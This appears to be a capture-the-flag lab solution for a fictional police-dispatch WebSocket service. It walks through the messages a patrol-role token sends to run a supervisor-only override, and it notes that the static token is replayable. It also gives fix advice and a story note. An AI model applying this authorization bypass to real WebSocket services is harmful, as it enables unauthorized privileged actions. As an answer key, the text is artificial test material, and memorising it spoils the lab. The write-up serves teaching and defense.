# Solution — vcpd-dispatch (M18)

**Vulnerability:** authorization enforced once at the WebSocket auth handshake and never re-checked per message; privileged commands trust any authenticated connection regardless of role. The session token is also static (no nonce/expiry), so it is replayable.

## Steps

1. **Get a low-privilege token:**
   ```
   POST /auth/patrol   ->   { token, role: "patrol" }
   ```

2. **Connect and authenticate once:**
   ```
   ws = connect ws://<host>/ws
   send {"type":"auth","token":"<patrol token>"}   ->   {"type":"auth.ok","role":"patrol"}
   send {"type":"status"}                           ->   current warrants
   ```

3. **Run the supervisor-only override from the patrol connection (k1 + k2):**
   ```
   send {"type":"override","warrantId":"VCPD-1986","action":"clear"}
   ->   {"type":"override.ok","dispatch_key":"<flag>","warrant":{...,"status":"CLEARED"}}
   ```
   The server never checks that `role === "supervisor"`; it only checks that the connection authenticated. The lab emits `impact.proven` with `by_role: "patrol"`, `authorized_role: "supervisor"`.

4. **Replay (demonstration):** the same static token authenticates a fresh connection — there is no per-session binding.

## Why the fix is the lesson

- Authorize **every message/command** against the connection's role, not just the initial handshake.
- Bind sessions to short-lived, single-use tokens; re-validate privileges server-side before each sensitive action; scope WebSocket connections to the least privilege needed.

## Story note

The override response notes the action was "escalated to smart-city-core" — the automated authority that increasingly drives VCPD dispatch, and the thread that runs through the whole campaign.
